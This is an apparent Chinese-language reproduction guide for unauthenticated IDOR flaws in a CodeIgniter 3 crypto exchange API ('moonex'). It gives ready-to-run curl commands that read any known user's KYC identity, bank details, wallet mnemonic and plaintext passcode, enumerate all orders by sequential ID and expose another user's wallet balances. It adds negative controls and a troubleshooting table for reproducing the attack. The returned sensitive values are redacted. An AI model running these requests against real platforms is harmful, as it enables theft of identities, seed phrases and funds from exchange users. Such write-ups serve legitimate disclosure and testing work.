# moonex CI3 API 未认证对象读取（user_id / order_id 直读）

## 0. 适用面与前置
- 产品形态：CodeIgniter 3 自研加密资产交易平台，PHP 应用，前端为 Flutter Web。
- 入口前缀：`/index.php/api/<controller>/<method>`（CI3 路由）。前端接口地图在 `main.dart.js`，刷新契约 `aV() -> blc() -> aru` 指向 `POST /index.php/api/api_key/generate_token`。
- 前置：目标网络可达；**零 Cookie / 零 Authorization / 零会话**。
- 输入：一个真实 `user_id`（`userdetails_new` / `userwallets` 需要）；`openorderdetails` 只需要顺序整数 `order_id`。
- 铁律：全程 `curl -sk --noproxy '*'`（或 requests `trust_env=False`）直连。经中间代理/MitM 会改写响应或 TLS 中断，产生假阴性。

## 1. 根因
`userdetails_new` / `userwallets` / `openorderdetails` 等控制器方法直接取 `$this->input->post('user_id')` / `'order_id'` 当 DB 查找键，
方法体内无 token/会话/归属校验，路由层也没有鉴权中间件。表现：**匿名请求与携带真实 Bearer 的响应 md5 逐字节相同**。

## 2. 决定性判据：匿名 == 带 Bearer
```bash
H='https://<target>'; J='Content-Type: application/x-www-form-urlencoded'
UID='<10位api_key前缀><10位Unix秒级时间戳>'
curl -sk --noproxy '*' -X POST -H "$J" --data "user_id=$UID" \
  "$H/index.php/api/userdetails_new" -o ud_anon.json
curl -sk --noproxy '*' -X POST -H "$J" -H "Authorization: Bearer <access_token>" \
  --data "user_id=$UID" "$H/index.php/api/userdetails_new" -o ud_auth.json
md5sum ud_anon.json ud_auth.json
```
实测：两者同为 `085f95bf26df6c6e0685231e9cb3d767`；把 8 个端点 × {匿名, Bearer} 共 16 发全跑一遍，
code / Content-Length / md5 全部一致 ⇒ 端点根本不读 Authorization。这是判定的核心，不可省略。

## 3. 未认证读取用户 PII（`userdetails_new`）
```bash
curl -sk --noproxy '*' -X POST -H 'Content-Type: application/x-www-form-urlencoded' \
  --data "user_id=$UID" "$H/index.php/api/userdetails_new"
```
返回 `200`，约 **2601 字节**：
```json
{"error_code":"valid","message":"User Details","data":{
  "name":"<REDACTED>","email":"<REDACTED>","mobile":"<REDACTED>",
  "pan_no":"<REDACTED>","account_no":"<REDACTED>","ifsc":"<REDACTED>",
  "bank_name":"<REDACTED>","acc_name":"<REDACTED>",
  "secret_phase":"<REDACTED 12 词助记词>",
  "passcode":"<REDACTED 明文登录口令>",
  "wallet_balance":"...","referral_code":"<REDACTED>","myteam":"...","total_usdt":"...","inr_balance":"..."
}}
```
即：KYC 身份、银行入账信息、**钱包助记词**、**明文 passcode** 一次全出。

### 负控（必做，排除"默认用户回退"）
随机串、改 1 位、旧格式 user_token 全部返回 `200` / **57 字节** `{"error_code":"invalid","message":"Invalid"}`。
只有存在且形态正确的 uid 才返回 2601 字节 ⇒ `user_id` 是真实查找键，不是恒返回同一份数据。

## 4. 未认证遍历任意订单（`openorderdetails`）
```bash
curl -sk --noproxy '*' -X POST -H 'Content-Type: application/x-www-form-urlencoded' \
  --data "user_id=$UID&order_id=1" "$H/index.php/api/openorderdetails"
```
返回 `200` / 约 868 字节，`data.user_id` 是**他人内部 ID**（与本请求传入的 uid 无关），并带
`orderid / coin_name / quantity / status / trade_details[{role,price}]`。
`order_id=2 / 3 / 100` 分别返回 buy / sell / cancelled 的不同订单 ⇒
① `user_id` 参数被完全忽略；② `order_id` 为顺序整数，可全量遍历（买卖方向、价格、数量、成交明细全暴露）。

## 5. 钱包身份分支越界（`userwallets`）
```bash
curl -sk --noproxy '*' -X POST -H 'Content-Type: application/x-www-form-urlencoded' \
  --data "user_id=" "$H/index.php/api/userwallets" -o uw_blank.json      # 200 / 13210B，17 币种
curl -sk --noproxy '*' -X POST -H 'Content-Type: application/x-www-form-urlencoded' \
  --data "user_id=$UID" "$H/index.php/api/userwallets" -o uw_uid.json    # 200 / 13000B
```
逐行 diff：空 `user_id` 版本的 KBC `balance=5 / price=5 / usd_price=0.075`，带本人 uid 版本 KBC 全为 0
⇒ 空参数回落到**另一个用户**的钱包行，同一接口存在两套身份分支。
注意 `user_id=1` / `user_id=2` 回 **61 字节** `"Input Error"`（有 uid 长度/形态校验），必须用完整 uid 串。

## 6. 同批端点
`openorders`（No Data / 57B）、`mypolicies`（No Records / 60B）、`withdrawhistory`（No Records / 60B）、
`blockuser/userslist`、`followuser/userslist`（No Users / 58B）——同样无鉴权，匿名与 Bearer 响应逐字节相同；
本次数据面为空，但鉴权面缺失一致，可复测（换有数据的账号实例）。

## 7. 刷新契约（只在需要 uid 时用）
```bash
curl -sk --noproxy '*' -X POST -H "Authorization: Bearer <refresh_token>" \
  "$H/index.php/api/api_key/generate_token"
```
`{"error_code":"valid","data":{"user_id":"<uid>","access_token":"...","refresh_token":"..."}}`
注意：GET/query 形态回 61 字节 `"Input Error"`，必须 POST + Authorization 头。
`user_id` 结构 = api_key 前缀（10 位）+ iat（10 位 Unix 秒）拼接，`referral_code` 与 api_key 同值
（据此可推断 uid 可枚举，但未伪造其它 iat 实测，勿据此主张"全量遍历"）。

## 8. 影响边界（不夸大）
- 已证实：零凭据读取任意**已知** user_id 的完整 KYC/银行资料/助记词/明文口令；按顺序整数遍历任意订单；
  空 user_id 读非本人钱包余额。
- 未做：未批量遍历、未调用任何写接口（下单/提现/改密/写库）；他人记录仅抽样 4 个 order_id + 1 份钱包。
- 流量说明：全程 `--noproxy '*'` 直连源站，未经平台采集代理。

## 9. 复现失败常见原因
| 现象 | 含义 |
|---|---|
| 200 / 57B `Invalid` | uid 不对（形态或长度），不是漏洞不存在 |
| 200 / 61B `Input Error` | 必填参数缺失或形态不符（短整数 uid 会这样） |
| 全站 404 | 路由前缀不同（试去掉 `index.php`），或打在了纯静态 SPA 域 |
| 匿名与 Bearer 的 md5 不同 | 该实例已加鉴权，本条不成立 |
| 任意 uid 都回同一份数据 | 默认用户回退假象，属假阳性 |
| TLS 000 / 连接重置 | 未直连，被代理或边缘层拦截 |